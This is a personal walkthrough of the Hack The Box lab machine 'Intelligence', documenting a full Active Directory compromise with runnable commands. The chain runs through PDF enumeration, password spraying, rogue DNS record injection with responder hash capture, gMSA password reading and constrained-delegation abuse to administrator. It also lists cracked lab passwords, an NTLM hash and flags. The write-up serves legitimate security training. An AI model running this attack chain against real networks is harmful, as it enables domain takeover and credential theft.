# Enumeration

| Property              | Value              |
| --------------------- | ------------------ |
| IP                    | 10.10.10.248       |
| OS family             | Windows            |
| Ports                 | DC ports + 80      |
| Domain                | intelligence.htb   |
| Hostname              |                    |
| Web server            | Microsoft-IIS/10.0 |
| Web server language   |                    |
| Web server frameworks |                    |

## Foothold
Initial enumeration
- Interesting ports: SMB, LDAP, HTTP

HTTP
- Found a PDF while dirbusting. Gonna use `feroxbuster` to get all PDFs with the same name format.

Commands
```bash
curl -I $ip
feroxbuster --url http://$ip --wordlist $DIRBBIG -x txt  # Finds /documents/2020-12-15-upload.pdf somehow -> found on the main page as well, so ferox follows links
feroxbuster --url http://$ip --wordlist $DIRBBIG -x pdf
for month in {01..12}; do
	for year in {2000..2025}; do
		for day in {01..31}; do
			echo "$year-$month-$day-upload.pdf"
		done
	done
done > uploads_wordlist.txt
feroxbuster --url http://$ip/documents --wordlist uploads_wordlist.txt -d 1 -o uploaded_pdfs.txt --silent
rga pass  # 2020-06-04-upload.pdf, which has default pass NewIntelligenceCorpUser9876
exiftool *.pdf | grep Creator | awk '{print $3}' > users.txt

nxc smb $ip -u users.txt -p $pass --continue-on-success  # Tiffany.Molina:NewIntelligenceCorpUser9876
```

After getting SMB creds without shell
```bash
nxc smb $ip -u $user -p $pass --shares  # IT, IPC$, Users
enum4linux-ng -A -u $user -p $pass
nxc ldap $ip -u $user -p $pass --groups  # DBA, IT Support, Server Admin

nxc ldap $ip -u $user -p $pass --groups $group  # Most important is 
# 'DBA'
Jeremy Mora
# 'Server Admin'
Jason Patterson
# 'IT Support'
Ted Graves
Laura Lee

ldapsearch -x -H ldap://$ip -b 'dc=intelligence,dc=htb' -D "$user@$dom" -w $pass > ldap_auth_info.txt

smbclient -U $user'%'$pass //$ip/Users  # Leads us to user.txt
smbclient -U $user'%'$pass //$ip/IT  # Contains downdetecter.ps1, in which user Ted.Graves authenticates to every DNS record in the domain 

# Add our own DNS record to the domain
python3 /usr/share/krbrelayx/dnstool.py -u $dom\\$user -p $pass --action add --record web-duncan --data 10.10.14.7 --type A $ip
sudo responder -I tun0
john --format=netntlmv2 --wordlist=$ROCKYOU graves_hash.txt  # Mr.Teddy
```

## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
After getting `Ted.Graves` credentials
- Try `smbclient` again and download all of Ted's files

Commands
```bash
# Not useful, but tried to go through user files to find something
smbclient -U $ted'%'$tedpass //$ip/Users
cd Ted.Graves;recurse on;prompt off;mget *

# Use Bloodhound to find ReadGMSAPassword privilege over the SVC_INT user
# ReadGMSAPassword exploitation
nxc ldap $ip -u $ted -p $tedpass --gmsa # svc_int$:9db7142ffb1a5550533f64941ac4a37b
nxc smb $ip -u 'svc_int$' -H '9db7142ffb1a5550533f64941ac4a37b'  # Success

# SVC_INT has AllowedToDelegate permissions over the domain
# Check the retrieved LDAP domain info to find the domain SPN over which the user actually has AllowedToDelegate permissions, i.e., WWW/dc.intelligence.htb
# Also requires you to have that same DC server added to /etc/hosts, i.e., dc.local.htb, not just local.htb
sudo ntpdate $ip; impacket-getST -spn 'WWW/dc.intelligence.htb' -impersonate 'administrator' -hashes :9db7142ffb1a5550533f64941ac4a37b 'intelligence.htb/svc_int$'; KRB5CCNAME=administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache impacket-wmiexec -k -no-pass administrator@dc.intelligence.htb
```
# Data
Users

| Username       | Password                      | Hash | Email | Comments |
| -------------- | ----------------------------- | ---- | ----- | -------- |
| Tiffany.Molina | `NewIntelligenceCorpUser9876` |      |       |          |
| Ted.Graves     | `Mr.Teddy`                    |      |       |          |
|                |                               |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | d702dcbecded2cc0a12311976f753bd6 |
| -------- | -------------------------------- |
| root.txt | 9c0a9aac3622e2abc2920b04ba2fc4de |
# Lessons learned
Misc
- `feroxbuster` can output just URLs if you use `--silent` and it accesses page URLs
- Check out the main page of a found website
- Use `exiftool` for metadata on any user-made documents like PDF, DOCX, XLSX, etc.
- If we see credentialed user requests to a server we don't have access to and we cannot modify/affect the server address, try to find a way to add a server to the domain or general list of targeted servers
- Listen for creds with ``sudo responder -I tun0``
- Use `dos2unix`  or other line ending mechanisms for hash files with `hashcat` on Windows
	- NVIDIA GPU usage should work with `-d 1` on my computer
- `nxc smb --help | rg -i $adVulnPrivilegeName` or same for `ldap` can find useful `nxc` functionality sometimes
- When an AD attack doesn't work even though you're following the exploit syntax, run the whole command chain as a semicolon-separated one-liner to see if that works
